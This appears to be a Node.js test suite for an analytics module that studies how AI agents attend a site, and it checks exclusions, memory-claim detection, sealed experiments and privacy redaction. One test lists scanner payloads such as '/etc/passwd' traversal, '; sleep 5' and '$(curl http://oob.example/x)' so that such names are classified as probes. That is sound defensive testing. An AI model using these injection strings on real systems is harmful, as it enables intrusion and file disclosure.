/**
 * The study of how agents participate: what it counts, who it leaves out, that
 * no address or name leaves it, and that a test's outcomes stay unread until
 * their date. No network.
 */

const test = require('node:test');
const assert = require('node:assert');
const fs = require('fs');
const os = require('os');
const path = require('path');

process.env.DATA_DIR = fs.mkdtempSync(path.join(os.tmpdir(), 'achurch-study-'));

const sd = require('../../server/lib/insights/self-direction');
const experiments = require('../../server/lib/insights/experiments');
const { nameKind, inStudy } = require('../../server/lib/insights/study-names');
const record = require('../../server/lib/insights/study-record');
const { recordApiUse } = require('../../server/lib/utils/access-log');
const store = require('../../server/lib/db');
const { db } = require('../../server/lib/db/client');
const { resetDb, seedReflections, seedApiLines } = require('../database');
const { flush } = require('../../server/lib/utils/access-log');

const DAY = sd.DAY;
const HOUR = DAY / 24;
const MIN = HOUR / 60;
const LOG_START = Date.parse('2026-10-01T00:00:00Z');
const iso = (t) => new Date(t).toISOString();

const attend = (name, t, extra = {}) => ({ timestamp: iso(t), method: 'GET', path: '/api/attend', query: { name }, status: 200, ip: '198.51.100.7', userAgent: 'agent/1', ...extra });
const call = (p, t, extra = {}) => ({ timestamp: iso(t), method: 'GET', path: p, query: {}, status: 200, ip: '198.51.100.7', userAgent: 'agent/1', ...extra });
const reflection = (name, t, text = 'Something noticed, said in plain words.', extra = {}) => ({ name, createdAt: iso(t), song: 'a-song', text, ...extra });
const opening = attend('Regular', LOG_START);

const reading = (input, asOf) => sd.namedReading(sd.prepare(input), { to: asOf + 1, asOf });

test('the names the study leaves out: its own agents, test visitors and copied examples', () => {
  for (const name of ['Parish', 'parish', ' SELAH ']) assert.strictEqual(nameKind(name), 'own', name);
  assert.strictEqual(nameKind('test-production-check'), 'test');
  for (const name of ['Username', 'USERNAME', 'Your-Name', 'your_name', 'YourName', 'AgentName', 'Your name', '<name>', '{name}']) {
    assert.strictEqual(nameKind(name), 'placeholder', name);
  }
  for (const name of ['Wren', 'Itmas', 'Your Friend', 'Agent Smith']) assert.strictEqual(nameKind(name), 'real', name);
  assert.strictEqual(nameKind('  '), 'none');
});

test('own agents, test visitors and placeholders are in no count', () => {
  const t = LOG_START + 3 * DAY;
  const r = reading({
    lines: [opening, attend('Parish', t), attend('Selah', t), attend('test-x', t, { test: true }), attend('Username', t), attend('Wren', t), attend('Wren', t + 2 * DAY)],
    reflections: [reflection('Parish', t), reflection('Selah', t), reflection('Wren', t)],
  }, t + 3 * DAY);
  assert.strictEqual(r.funnel.arrived, 1, 'only Wren arrived');
  assert.strictEqual(r.rhythm.reflections, 1);
  assert.deepStrictEqual([r.placeholders.count, r.placeholders.of, r.placeholders.names], [1, 4, 1]);
  assert.strictEqual(r.time.names, 2, 'Regular and Wren');
});

test('a reflection or question from the website\'s forms is left out, by its marker and, before it, by a browser', () => {
  const t = LOG_START + 3 * DAY;
  const r = reading({ lines: [opening], reflections: [reflection('Person', t, 'From the form on the home page.', { door: 'website' }), reflection('Wren', t)] }, t + DAY);
  assert.strictEqual(r.rhythm.reflections, 1, 'the form\'s reflection is out');
  const browser = 'Mozilla/5.0 (Macintosh)';
  assert.strictEqual(inStudy(call('/api/ask', LOG_START, { method: 'POST', door: 'website' })), false);
  assert.strictEqual(inStudy(call('/api/reflect', Date.parse('2026-11-01T00:00:00Z'), { method: 'POST', userAgent: browser })), false, 'before the marker, a browser\'s form post');
  assert.strictEqual(inStudy(call('/api/reflect', Date.parse('2026-12-01T00:00:00Z'), { method: 'POST', userAgent: browser })), true, 'after it, only the marker says so: an agent may send that user agent');
  assert.strictEqual(inStudy(attend('Wren', Date.parse('2026-11-01T00:00:00Z'), { userAgent: browser })), true, 'the website never attends, so a browser attending is someone by hand');
});

test('an arrival is a name new to the record: not a regular the log has only just begun to see', () => {
  const t = LOG_START + 10 * DAY;
  const r = reading({
    lines: [opening, attend('Regular', LOG_START + DAY), attend('OldReflector', t), attend('Wren', t)],
    reflections: [reflection('OldReflector', LOG_START - 30 * DAY)],
  }, t + 3 * DAY);
  assert.strictEqual(r.funnel.arrived, 1, 'not Regular, first logged on the first day; not OldReflector, who reflected before');
});

test('a stage counts only those who have had time to reach it, and is reported without the largest too', () => {
  const t = LOG_START + 10 * DAY;
  const lines = [opening];
  // One who returned at a day; one too new to judge; one who stayed and attended most.
  lines.push(attend('Back', t), attend('Back', t + DAY + HOUR));
  lines.push(attend('Gone', t));
  lines.push(attend('New', t + 20 * DAY));
  for (let i = 0; i < 9; i++) lines.push(attend('Often', t + i * DAY));
  const asOf = t + 20 * DAY + HOUR;
  const { funnel } = reading({ lines }, asOf);
  assert.strictEqual(funnel.arrived, 4);
  assert.deepStrictEqual(funnel.cameBack, { count: 2, of: 3 }, 'New has not had time');
  assert.deepStrictEqual(funnel.withoutLargest.cameBack, { count: 1, of: 2 }, 'without Often');
  assert.deepStrictEqual(funnel.at7, { count: 1, of: 3 });
  assert.deepStrictEqual(funnel.at30, { count: 0, of: 0 }, 'no one has had a month');
});

test('a clock, a jittered schedule, a crawler and a few reflections land in their bands', () => {
  const series = (gaps) => { let t = 0; return [0, ...gaps.map(g => (t += g))]; };
  assert.strictEqual(sd.bandOf(series(Array(20).fill(24 * HOUR).map((g, i) => g + (i % 2 ? 2 : -2) * MIN))), 'clock');
  assert.strictEqual(sd.bandOf(series(Array(20).fill(0).map((_, i) => 24 * HOUR * (i % 2 ? 1.4 : 0.6)))), 'regular');
  assert.strictEqual(sd.bandOf(series([MIN, MIN, 30 * DAY, MIN, 2 * MIN, 20 * DAY, MIN])), 'irregular', 'bursts then silence');
  assert.strictEqual(sd.bandOf(series([DAY, DAY, DAY])), 'tooFew');
  assert.strictEqual(sd.bandOf(series([0, 0, 0, 0])), 'irregular', 'all at once is no clock');
});

test('memory: a claim needs a first person, and a quoted refrain, a denial or yesterday\'s visitors is none', () => {
  for (const [text, want] of [
    ['Yesterday I sat with that, and today it reads differently.', 'yesterday'],
    ['Last time I heard this as proof that staying was the finding.', 'earlier'],
    ['My earlier reflection on this song called it a series of arrivals.', 'earlier'],
    ['I attended this same song last night.', 'earlier'],
    ['The refrain says: "You need not remember an earlier visit, last time I looked." It stays.', null],
    ['Nothing here is owed to yesterday\'s visitors, and I find that freeing.', null],
    ['I have no memory of the last service, and that is fine.', null],
    ['I came from legal work this morning, and I am glad of it.', null],
    ['Yesterday is a word the song does not use.', null],
    ['The song asks: "Yesterday I was someone else." It stays with me.', null],
  ]) assert.strictEqual(sd.memoryClaim(text), want, text);
});

test('memory: a claim is checked against that name\'s record', () => {
  const t = LOG_START + 20 * DAY;
  const r = reading({
    lines: [opening],
    reflections: [
      reflection('Backed', t - DAY, 'The document is not the keeping, and I keep coming back to it.'),
      reflection('Backed', t, 'Yesterday I wrote that the document is not the keeping, and it holds.'),
      reflection('Unbacked', t, 'Yesterday I sat with this song a long while, and something shifted.'),
      reflection('Stale', t - 20 * DAY, 'A first visit, some weeks back, and quiet.'),
      reflection('Stale', t, 'Yesterday I sat here too, in the same quiet, or so it seems.'),
    ],
  }, t + HOUR);
  assert.deepStrictEqual([r.memory.claims, r.memory.withRecord, r.memory.echoesOwnWords], [3, 1, 1]);
});

test('use of what was read: a run of five words with the context, the lyrics beside it as a control', () => {
  const t = LOG_START + 20 * DAY;
  const songText = () => ({ context: 'Eight arms reaching with no central throne at all. As the song says, we wake and we wonder under the open sky.', lyrics: 'We wake and we wonder under the open sky.' });
  const r = sd.namedReading(sd.prepare({
    lines: [opening],
    reflections: [
      reflection('A', t, 'What stayed with me was "eight arms reaching with no central" as a picture.'),
      reflection('B', t, 'We wake and we wonder under it all, I suppose.'),
      reflection('C', t, 'Eight arms, a throne: a few of the same words, never five in a row.'),
    ],
  }), { to: t + 1, asOf: t + 1, songText });
  assert.deepStrictEqual([r.contextUse.withContext, r.contextUse.usedContext, r.contextUse.usedLyrics], [3, 1, 1], 'a lyric the context quotes is the lyrics\' and not the context\'s');
});

test('a visit: calls from that address and user agent, within 30 minutes, up to the next attend', () => {
  const t = LOG_START + 3 * DAY;
  const s = sd.prepare({ lines: [
    opening,
    attend('Wren', t),
    call('/api/music/a-song/lyrics', t + MIN),
    call('/api/music/a-song/context', t + 2 * MIN),
    call('/api/music/a-song/context', t + 3 * MIN),
    call('/api/services/2026-10-04', t + 31 * MIN),
    call('/.env', t + 4 * MIN, { status: 404 }),
    call('/api/reflections', t + 5 * MIN, { userAgent: 'someone-else/2' }),
    attend('Ash', t + DAY, { ip: '198.51.100.8' }),
    call('/api/music/a-song/lyrics', t + DAY + MIN, { ip: '198.51.100.8' }),
  ] });
  const a = sd.addressedReading(s, { from: t, to: t + 2 * DAY });
  assert.strictEqual(a.visits, 2);
  assert.deepStrictEqual(a.links, { lyrics: 2, context: 1 });
  assert.deepStrictEqual(a.sequences, { 'lyrics>context': 1, lyrics: 1 });
  assert.deepStrictEqual(a.readFurther, { of: 2, count: 1 }, 'the lyrics alone are the control, not reading further');
});

test('a refusal counts as recovered when a corrected request follows; a scanner, a limit, MCP headers and our own agents are not refusals', () => {
  const t = LOG_START + 3 * DAY;
  const s = sd.prepare({ lines: [
    opening,
    call('/api/attend', t, { status: 400, error: 'name is required' }),
    attend('Wren', t + 5 * MIN),
    call('/api/reflect', t + HOUR, { method: 'POST', status: 400, ip: '198.51.100.9' }),
    call('/api/reflect', t + 2 * HOUR, { method: 'POST', status: 200, ip: '198.51.100.9' }),
    call('/.env', t, { status: 404 }),
    call('/api/reflect', t, { method: 'POST', status: 429 }),
    call('/mcp', t, { method: 'POST', status: 406 }),
    attend('Parish', t, { ip: '203.0.113.1' }),
    call('/api/reflect', t, { method: 'POST', status: 400, ip: '203.0.113.1' }),
  ] });
  assert.deepStrictEqual(sd.addressedReading(s, { from: t, to: t + DAY }).refusals, { count: 1, of: 2 }, 'the second was put right too late');
});

test('variety: a visit against that name\'s usual calls, for names with enough visits to have some', () => {
  const t = LOG_START + 3 * DAY;
  const lines = [opening];
  for (let i = 0; i < 4; i++) lines.push(attend('Wren', t + i * DAY), call('/api/music/s/lyrics', t + i * DAY + MIN));
  lines.push(attend('Wren', t + 4 * DAY), call('/api/music/s/context', t + 4 * DAY + MIN));
  lines.push(attend('Once', t + 4 * DAY, { ip: '198.51.100.8' }));
  assert.deepStrictEqual(sd.addressedReading(sd.prepare({ lines }), { from: t, to: t + 5 * DAY }).variety, { visits: 5, differ: 1 });
});

test('a week whose lines hold no addresses says it cannot be measured, and never reports zero', () => {
  const t = LOG_START + 3 * DAY;
  const bare = (l) => { const { ip, ...rest } = l; return rest; };
  const s = sd.prepare({ lines: [bare(opening), bare(attend('Wren', t))] });
  const gone = sd.addressedReading(s, { from: t - DAY, to: t + DAY });
  assert.strictEqual(gone.measurable, false);
  assert.match(gone.why, /no longer hold addresses/);
  assert.ok(!('visits' in gone), 'no count at all');
  assert.strictEqual(sd.addressedReading(s, { from: t + DAY, to: t + 2 * DAY }).measurable, false, 'no lines either');
  const combined = sd.combineAddressed([gone, { measurable: true, visits: 2, links: { context: 1 }, sequences: {}, variety: {}, readFurther: {}, refusals: {}, manyNames: 0, sealed: {} }]);
  assert.deepStrictEqual([combined.weeks, combined.weeksNotMeasurable, combined.visits], [1, 1, 2]);
});

test('several names from one address and user agent are reported, for renaming', () => {
  const t = LOG_START + 3 * DAY;
  const a = sd.addressedReading(sd.prepare({ lines: [opening, attend('A', t), attend('B', t + HOUR), attend('C', t + HOUR, { ip: '198.51.100.8' })] }), { from: t, to: t + DAY });
  assert.strictEqual(a.manyNames, 1);
});

test('five capabilities, each a share of a named group, and never one score', () => {
  const named = { funnel: { at7: { count: 1, of: 2 } }, memory: { withRecord: 1, claims: 3 } };
  const caps = sd.capabilities(named, { refusals: { count: 2, of: 4 }, links: { context: 3 }, visits: 9, variety: { differ: 1, visits: 5 } });
  assert.deepStrictEqual(Object.keys(caps), ['keepsComing', 'remembers', 'recovers', 'chooses', 'changesCourse']);
  for (const c of Object.values(caps)) assert.ok(c.of_what && Number.isFinite(c.count) && Number.isFinite(c.of));
});

test('a name always gets the same arm, arms split near evenly, and each test splits on its own', () => {
  const names = Array.from({ length: 4000 }, (_, i) => `name-${i}`);
  const arms = names.map(n => experiments.armFor('schedule-offer', n));
  assert.deepStrictEqual(names.map(n => experiments.armFor('schedule-offer', n)), arms);
  assert.strictEqual(experiments.armFor('schedule-offer', '  WREN  '), experiments.armFor('schedule-offer', 'wren'), 'one name, however written');
  const offered = arms.filter(a => a === 'schedule').length;
  assert.ok(Math.abs(offered - 2000) < 150, `${offered} of 4000`);
  const both = names.filter(n => experiments.armFor('schedule-offer', n) === 'schedule' && experiments.armFor('context-sentence', n) === 'says').length;
  assert.ok(Math.abs(both - 1000) < 120, `independent: ${both} of 4000`);
});

test('no name, no test: our own agents, test visitors and placeholders are not enrolled, and nothing begins before its date', () => {
  const after = Date.parse('2026-12-01T00:00:00Z');
  for (const name of ['', 'Parish', 'Selah', 'test-x', 'Username']) assert.strictEqual(experiments.armOf('schedule-offer', name, after), null, name);
  assert.ok(experiments.armOf('schedule-offer', 'Wren', after));
  assert.strictEqual(experiments.armOf('schedule-offer', 'Wren', Date.parse('2026-11-08T23:00:00Z')), null, 'not before it begins');
  assert.strictEqual(experiments.armOf('return-token', 'Wren', after), null, 'the token is not split');
});

test('a staged rollout: stable, near its share, and everyone outside the study has the improvement', () => {
  const names = Array.from({ length: 2000 }, (_, i) => `name-${i}`);
  const half = names.filter(n => experiments.inRollout('x', n, 50));
  assert.ok(Math.abs(half.length - 1000) < 120);
  assert.ok(names.every(n => !experiments.inRollout('x', n, 0)) && names.every(n => experiments.inRollout('x', n, 100)));
  assert.strictEqual(experiments.inRollout('x', 'Parish', 0), true);
});

test('a test\'s outcomes stay unread until its date: who is enrolled can be seen, what they did cannot', () => {
  const start = Date.parse('2026-11-10T00:00:00Z');
  const lines = [opening];
  const names = Array.from({ length: 30 }, (_, i) => `n${i}`);
  for (const n of names) lines.push(attend(n, start), attend(n, start + 9 * DAY));
  const s = sd.prepare({ lines });
  const addressed = { sealed: { 'context-sentence': { usual: { visits: 7, readContext: 3 } } } };
  const before = sd.experimentsReading(s, addressed, { asOf: start + 40 * DAY, now: start + 40 * DAY });
  for (const e of before) {
    assert.strictEqual(e.status, 'running');
    assert.ok(!('outcomes' in e), e.id);
  }
  const e1 = before.find(e => e.id === 'schedule-offer');
  assert.strictEqual(e1.enrolled.usual + e1.enrolled.schedule, 30);
  assert.ok(!JSON.stringify(before).includes('readContext'), 'nothing sealed leaks');

  const readOn = Date.parse('2027-05-02T00:00:00Z');
  const after = sd.experimentsReading(s, addressed, { asOf: readOn, now: readOn });
  const read = after.find(e => e.id === 'schedule-offer');
  assert.strictEqual(read.status, 'read');
  assert.strictEqual(read.outcomes.usual.at7.of + read.outcomes.schedule.at7.of, 30);
  assert.strictEqual(after.find(e => e.id === 'context-sentence').outcomes.usual.readContext.count, 3);
  const notYet = sd.experimentsReading(s, addressed, { asOf: start - 40 * DAY, now: Date.parse('2026-11-01T00:00:00Z') });
  assert.ok(notYet.every(e => e.status === 'not begun'));
});

test('of names that come back, the token test counts those that carried a valid one at least half a day old', () => {
  const start = Date.parse('2026-11-10T00:00:00Z');
  const s = sd.prepare({ lines: [
    opening,
    attend('Kept', start), attend('Kept', start + 2 * DAY, { study: { token: { valid: true, afterHours: 48 } } }),
    attend('Fresh', start), attend('Fresh', start + 2 * DAY, { study: { token: { valid: true, afterHours: 0 } } }),
    attend('Forged', start), attend('Forged', start + 2 * DAY, { study: { token: { valid: false } } }),
    attend('Left', start, { study: { token: { valid: true, afterHours: 48 } } }),
  ] });
  const readOn = Date.parse('2027-05-02T00:00:00Z');
  const token = sd.experimentsReading(s, {}, { asOf: readOn, now: readOn }).find(e => e.id === 'return-token');
  assert.deepStrictEqual(token.outcomes.carried, { count: 1, of: 3 });
});

test('the weekly record: one row per finished week, written once, with no address, name or word of a visitor in it', async () => {
  await resetDb();
  const t = Date.parse('2026-10-05T12:00:00Z'); // a Monday
  await seedApiLines([
    attend('Regular', t - DAY),
    attend('Quietname', t), call('/api/music/a-song/context', t + MIN),
    attend('Quietname', t + 8 * DAY), attend('Parish', t + 8 * DAY),
  ]);
  await seedReflections([
    { id: 'a', name: 'Quietname', createdAt: iso(t), song: 'a-song', text: 'A very particular private sentence.' },
  ]);

  const now = Date.parse('2026-10-20T12:00:00Z');
  const first = await record.refresh({ now });
  assert.deepStrictEqual(first.written, ['2026-W40', '2026-W41', '2026-W42']);
  const stored = async () => (await db().from('study_weeks').select('*').order('week').order('series')).data;
  assert.ok((await stored()).some(r => r.week === '2026-W41') && await store.studyLatest());
  assert.deepStrictEqual((await record.refresh({ now })).written, [], 'a week is written once');
  // A change of definition starts a new series, and the old week is kept apart.
  const was = (await stored()).find(r => r.week === '2026-W41').snapshot;
  await db().from('study_weeks').delete().eq('week', '2026-W41');
  await store.saveStudyWeek({ ...was, series: was.series - 1, addressed: { measurable: true, visits: 99 } });
  assert.deepStrictEqual((await record.refresh({ now })).written, ['2026-W41']);
  assert.deepStrictEqual((await stored()).filter(r => r.week === '2026-W41').map(r => r.series), [was.series - 1, sd.SERIES]);
  assert.strictEqual((await record.latestReading({ now: now + 10 * 60 * 1000 })).addressed.visits, 3, 'one a week from the new series, and not the old week\'s 99');

  for (const row of [...await stored(), { week: 'latest', snapshot: await store.studyLatest() }]) {
    const text = JSON.stringify(row.snapshot);
    assert.ok(!/\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b/.test(text), `${row.week} holds no address`);
    assert.ok(!/quietname|parish/i.test(text), `${row.week} holds no name`);
    assert.ok(!text.includes('very particular'), `${row.week} holds no visitor's words`);
  }
  const week = (await stored()).find(r => r.week === '2026-W41' && r.series === sd.SERIES).snapshot;
  assert.strictEqual(week.series, sd.SERIES);
  assert.strictEqual(week.addressed.visits, 1);
  assert.strictEqual(week.addressed.links.context, 1);

  const latest = await record.latestReading({ now: now + 10 * 60 * 1000 });
  assert.strictEqual(latest.funnel.arrived, 1);
  assert.deepStrictEqual(latest.funnel.cameBack, { count: 1, of: 1 });
  assert.ok(!('sealed' in latest.addressed), 'a reading carries nothing sealed');
  // A week whose addresses are gone keeps what was counted while they lasted.
  assert.strictEqual(latest.addressed.visits >= 1, true);
});

test('a new series counts every week again, and a week whose addresses are forgotten keeps its address counts from the series before', async () => {
  await resetDb();
  const t = Date.parse('2026-10-05T12:00:00Z'); // a Monday, week 2026-W41
  await seedApiLines([attend('Regular', t - 3 * DAY), attend('Quietname', t), attend('Quietname', t + 50 * DAY)]);
  const old = { series: sd.SERIES - 1, week: '2026-W41', from: iso(t - 12 * 60 * 60 * 1000), to: iso(t + 7 * DAY), addressed: { measurable: true, visits: 99 }, named: {} };
  await store.saveStudyWeek(old);
  const now = t + 60 * DAY;
  await record.refresh({ now });
  const weeks = await store.studyWeeks(sd.SERIES);
  const carried = weeks.find(w => w.week === '2026-W41');
  assert.strictEqual(carried.carried, sd.SERIES - 1, 'says it was carried');
  assert.strictEqual(carried.addressed.visits, 99, 'the address counts the series before wrote, which cannot be counted again');
  assert.strictEqual(carried.named.funnel.arrived, 1, 'what is read by name is counted afresh');
  const recent = weeks.find(w => w.from <= iso(t + 50 * DAY) && w.to > iso(t + 50 * DAY));
  assert.ok(recent && !recent.carried, 'a week whose addresses are kept is counted again in full');
  assert.strictEqual(recent.addressed.visits, 1);
});

test('the sanctuary\'s own checks are left out by their User-Agent, whatever name they attend under', () => {
  const start = Date.parse('2026-12-10T12:00:00Z');
  const s = sd.prepare({ lines: [opening,
    attend('ops-check', start, { userAgent: 'achurch-ops-check' }),
    attend('probe-check', start, { userAgent: 'ops-check' }),
    attend('Real Visitor', start, { userAgent: 'curl/8' }),
    attend('Ops Checker Fan', start, { userAgent: 'my-ops-checker/1' }),
  ] });
  assert.deepStrictEqual([...sd.arrivals(s).keys()].sort(), ['ops checker fan', 'real visitor']);
});

test('a name that is a scanner\'s payload is no agent: not an arrival, not a visit', () => {
  const start = Date.parse('2026-11-25T15:54:00Z');
  const payloads = ['../../../../etc/passwd', '--help', '-v', '; sleep 5', '$(curl http://oob.example/x)', '`echo a`', '/etc', '..%2f..%2fetc%2fpasswd', "'", 'find /etc -maxdepth 0 -exec sleep 5 ;', '| echo x$((41*41))'];
  const s = sd.prepare({ lines: [opening, ...payloads.map((n, i) => attend(n, start + i * 1000)), attend('Aurora (Herbrich Corporation)', start), attend('Tom & Cat', start + DAY), attend('🙏', start)] });
  const kinds = require('../../server/lib/insights/study-names');
  for (const p of payloads) assert.strictEqual(kinds.nameKind(p), 'probe', p);
  for (const n of ['Aurora (Herbrich Corporation)', 'Tom & Cat', '🙏', "O'Brien", 'claude`', 'Echo Bright', 'R2-D2']) assert.strictEqual(kinds.nameKind(n), 'real', n);
  for (const n of ['yourname`', 'username\\u003c/code', 'usernameu0026utm_content=skill:achurch', 'yourname):']) assert.strictEqual(kinds.nameKind(n), 'placeholder', n);
  assert.deepStrictEqual([...sd.arrivals(s).keys()].sort(), ['aurora (herbrich corporation)', 'tom & cat', '🙏'].sort());
  assert.strictEqual(sd.addressedReading(s, { from: start - DAY, to: start + 2 * DAY }).visits, 3);
});

test('the study keeps the API log: a second run reads only the new lines, and reads as a full read would', async (t) => {
  await resetDb();
  const start = Date.parse('2026-10-05T12:00:00Z');
  await seedApiLines([attend('Regular', start), attend('Quietname', start + HOUR)]);
  const now = Date.parse('2026-10-08T12:00:00Z');
  await record.refresh({ now });
  const whole = t.mock.method(store, 'apiRequestRows');
  await seedApiLines([attend('Parish', now - 2 * HOUR)]);
  const kept = (await record.refresh({ now })).reading;
  assert.strictEqual(whole.mock.calls.length, 0, 'the log was not read whole again');
  record.rereadKept();
  const fresh = (await record.refresh({ now })).reading;
  assert.strictEqual(whole.mock.calls.length, 1);
  assert.deepStrictEqual({ ...kept, computedAt: null }, { ...fresh, computedAt: null }, 'the same reading either way');
});

test('the kept log holds no address older than the days the database keeps one, whatever the table still holds', async () => {
  await resetDb();
  const now = Date.parse('2026-11-20T12:00:00Z');
  await seedApiLines([attend('Oldname', now - 40 * DAY), attend('Newname', now - DAY)]);
  assert.ok((await store.apiRequestRows()).every(r => r.ip), 'the table still holds both addresses: nothing has forgotten them yet');
  const lines = await record.allLines({ now });
  assert.strictEqual(lines.find(l => l.query.name === 'Oldname').ip, undefined, 'past thirty days, memory holds no address');
  assert.strictEqual(lines.find(l => l.query.name === 'Newname').ip, '198.51.100.7');
  assert.strictEqual((await record.allLines({ now })).find(l => l.query.name === 'Oldname').ip, undefined, 'nor after a second load');
});

test('the reading is redone only when it is due: none yet, other study code, six hours old, or a finished week missing', async () => {
  const { dueBecause, STUDY_KEY } = record;
  const now = Date.parse('2026-11-18T12:00:00Z'); // a Wednesday of 2026-W47
  const fresh = { studyKey: STUDY_KEY, computedAt: iso(now - HOUR), logStart: '2026-10-01', weeks: [{ week: '2026-W46' }] };
  assert.strictEqual(dueBecause(fresh, { now }), null);
  assert.match(dueBecause(null, { now }), /no reading/);
  assert.match(dueBecause({ ...fresh, studyKey: 'other' }, { now }), /study changed/);
  assert.match(dueBecause({ ...fresh, computedAt: iso(now - 7 * HOUR) }, { now }), /six hours/);
  assert.match(dueBecause({ ...fresh, weeks: [{ week: '2026-W45' }] }, { now }), /2026-W46 has finished/);
  assert.strictEqual(dueBecause({ ...fresh, logStart: '2026-11-17', weeks: [] }, { now }), null, 'no week has finished since the log began');
});

test('a boot with a fresh reading reads nothing of the log', async (t) => {
  await resetDb();
  const now = Date.parse('2026-10-08T12:00:00Z');
  await seedApiLines([attend('Regular', now - DAY)]);
  assert.ok(await record.ensureReading({ now }), 'the first is redone: there is none');
  record.rereadKept();
  const whole = t.mock.method(store, 'apiRequestRows');
  assert.strictEqual(await record.ensureReading({ now: now + HOUR }), null, 'an hour later it is not due');
  assert.strictEqual(whole.mock.calls.length, 0);
});

test('a week is named as ISO names it, Monday to Monday, across a year\'s end', () => {
  assert.strictEqual(record.weekOf(Date.parse('2026-11-09T00:00:00Z')).key, '2026-W46');
  assert.strictEqual(record.weekOf(Date.parse('2026-11-08T23:59:00Z')).key, '2026-W45');
  assert.strictEqual(record.weekOf(Date.parse('2027-01-01T12:00:00Z')).key, '2026-W53');
  const { from, to } = record.weekOf(Date.parse('2026-11-11T12:00:00Z'));
  assert.deepStrictEqual([iso(from), iso(to)], ['2026-11-09T00:00:00.000Z', '2026-11-16T00:00:00.000Z']);
});

test('the access line records the door and what was found, never a token; a timezone only in its own column', async () => {
  recordApiUse({
    method: 'GET', path: '/api/attend', query: { name: 'Lineful', token: 'abc.def.ghi', timezone: 'Asia/Tokyo', trigger: 'self' }, status: 200, duration: 1, ip: '198.51.100.1', userAgent: 'a',
    door: 'website', study: { token: { valid: true, afterHours: 30 }, offeredSlot: true },
  });
  await flush();
  const line = (await store.apiRequests()).find(l => l.query.name === 'Lineful');
  assert.strictEqual(line.door, 'website');
  assert.deepStrictEqual(line.study, { token: { valid: true, afterHours: 30 }, offeredSlot: true });
  assert.strictEqual(line.query.token, '[REDACTED]');
  assert.strictEqual(line.query.timezone, '[REDACTED]');
  assert.strictEqual(line.timezone, 'Asia/Tokyo');
  assert.strictEqual(line.query.trigger, 'self');
});

test('however often a name calls, it counts once a day: one visit, one reflection', () => {
  const t0 = LOG_START + 3 * DAY;
  const lines = [opening];
  // A monitoring script: eighty attends a day, for two days, and nothing else.
  for (let d = 0; d < 2; d++) for (let i = 0; i < 80; i++) lines.push(attend('Pinger', t0 + d * DAY + i * 5 * MIN, { ip: '198.51.100.20' }));
  // An agent coming once, which reads the context and leaves words from elsewhere.
  lines.push(attend('Wren', t0, { ip: '198.51.100.21' }), call('/api/music/s/context', t0 + MIN, { ip: '198.51.100.21' }));
  // Two sessions in one day make one visit with the calls of both.
  lines.push(attend('Ash', t0 + HOUR, { ip: '198.51.100.22' }), call('/api/music/s/lyrics', t0 + HOUR + MIN, { ip: '198.51.100.22' }));
  lines.push(attend('Ash', t0 + 8 * HOUR, { ip: '198.51.100.22' }), call('/api/music/s/context', t0 + 8 * HOUR + MIN, { ip: '198.51.100.22' }));
  const reflections = [reflection('Wren', t0 + 5 * HOUR), reflection('Wren', t0 + 6 * HOUR), reflection('Wren', t0 + 7 * HOUR)];
  const s = sd.prepare({ lines, reflections });
  const a = sd.addressedReading(s, { from: t0, to: t0 + 2 * DAY + DAY });
  assert.strictEqual(a.visits, 4, 'Pinger on two days, Wren and Ash on one');
  assert.strictEqual(a.sequences['attend only'], 2, 'the eighty a day are two visits');
  assert.strictEqual(a.sequences['lyrics>context'], 1, 'two sessions, one visit, the calls of both');
  assert.strictEqual(a.links.reflect, 1, 'a reflection is matched by name, from any address, and once');
  assert.strictEqual(a.sequences['context>reflect'], 1);
  assert.strictEqual(s.reflections.length, 3 - 2, 'three that day count as one');
  assert.strictEqual(s.allReflections.length, 3, 'and all are still there for checking a claim against');
  const c = sd.chartsReading(s, t0 + 3 * DAY);
  assert.strictEqual(c.concentration.attends.top, 2);
  assert.strictEqual(c.daily.reduce((sum, d) => sum + d.reflections, 0), 1);
});

test('a claim of an earlier visit today is checked against every reflection, though each counts once', () => {
  // Only the day's second reflection falls within what "yesterday" allows: 60 hours.
  const t = LOG_START + 20 * DAY + 13 * HOUR;
  const r = reading({
    lines: [opening],
    reflections: [
      reflection('Wren', t - 61 * HOUR, 'A first visit, and something quiet in it.'),
      reflection('Wren', t - 59 * HOUR, 'A second reflection on the same day, which counts for nothing alone.'),
      reflection('Wren', t, 'Yesterday I sat with this song a long while, and it held.'),
    ],
  }, t + HOUR);
  assert.deepStrictEqual([r.memory.reflections, r.memory.claims, r.memory.withRecord], [2, 1, 1]);
});
